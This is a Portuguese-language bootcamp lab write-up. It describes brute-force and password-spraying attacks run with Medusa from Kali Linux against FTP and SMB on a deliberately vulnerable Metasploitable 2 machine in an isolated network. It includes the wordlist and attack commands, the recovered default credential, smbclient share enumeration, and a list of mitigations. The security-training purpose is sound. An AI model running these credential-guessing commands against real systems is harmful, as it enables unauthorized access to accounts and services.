# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático do bootcamp Santander Cibersegurança do Zero à Prática (DIO).
Simulação controlada de força bruta em laboratório isolado, com foco em entender o ataque e como mitigá-lo.

## Ambiente de laboratório

- VirtualBox com duas máquinas virtuais em rede **host-only** isolada (sem internet e sem acesso à rede doméstica):
  - **Kali Linux** — máquina atacante, com a ferramenta Medusa.
  - **Metasploitable 2** — máquina alvo, propositalmente vulnerável, feita para treino.
- IP do alvo no laboratório: `192.168.56.101`
- Conectividade validada com `ping 192.168.56.101` a partir da Kali, com respostas abaixo de 1 ms.

## Wordlists

Criadas na Kali com usuários e senhas comuns, seguindo as aulas do projeto:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
cat users.txt pass.txt
```

Arquivos neste repositório: `wordlists/users.txt` e `wordlists/pass.txt`.

![Criação das wordlists na Kali](images/evidencia-1-wordlists.png)

## Cenário 1: força bruta em FTP

Comando executado na Kali:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp
```

Resultado: o Medusa testou as combinações das wordlists e encontrou a credencial
`msfadmin` / `msfadmin`, registrada na saída como
`ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`.

![Medusa contra o FTP do alvo](images/evidencia-2-medusa-ftp.png)

## Cenário 2: password spraying em SMB

Comando executado na Kali:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M smbnt
```

Resultado: mesma credencial encontrada no SMB, com acesso administrativo:
`ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`.

![Medusa contra o SMB do alvo](images/evidencia-3-medusa-smb.png)

## Validação do acesso com smbclient

Com a credencial obtida, o acesso foi validado listando os compartilhamentos do alvo:

```bash
smbclient -L //192.168.56.101 -U msfadmin%msfadmin
```

O alvo expôs os compartilhamentos `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e o
diretório home do usuário `msfadmin`, confirmando o acesso.

![Validação com smbclient](images/evidencia-4-smbclient.png)

## O que aprendi

- Como um ataque de brute force / password spraying funciona na prática: uma ferramenta
  automatiza tentativas de login combinando listas de usuários e senhas comuns até acertar.
- Senhas fracas, padrão ou iguais ao nome do usuário caem em segundos: a credencial do
  alvo estava nas duas wordlists pequenas usadas no laboratório.
- A mesma credencial fraca abriu dois serviços diferentes, FTP e SMB, e no SMB ainda
  com acesso administrativo. Reutilização de senha multiplica o impacto.
- Serviços antigos e desnecessários expostos, como FTP e SMB sem proteção, são portas
  de entrada mesmo sem nenhuma falha sofisticada.

## Mitigação e prevenção

- Senhas longas e únicas, com gerenciador de senhas. Nunca senha igual ao usuário ou padrão de fábrica.
- Autenticação multifator (MFA) sempre que possível.
- Bloqueio/limitação de tentativas e atraso progressivo após falhas de login.
- Desativar serviços desnecessários e manter sistemas atualizados.
- Monitorar logs de autenticação e alertar sobre tentativas repetidas.
- Nunca expor serviços como SMB e FTP diretamente à internet; restringir por rede e firewall.

## Aviso

Todos os testes foram feitos em ambiente de laboratório isolado, contra uma máquina
propositalmente vulnerável criada para treino. Nenhum sistema real foi alvo.
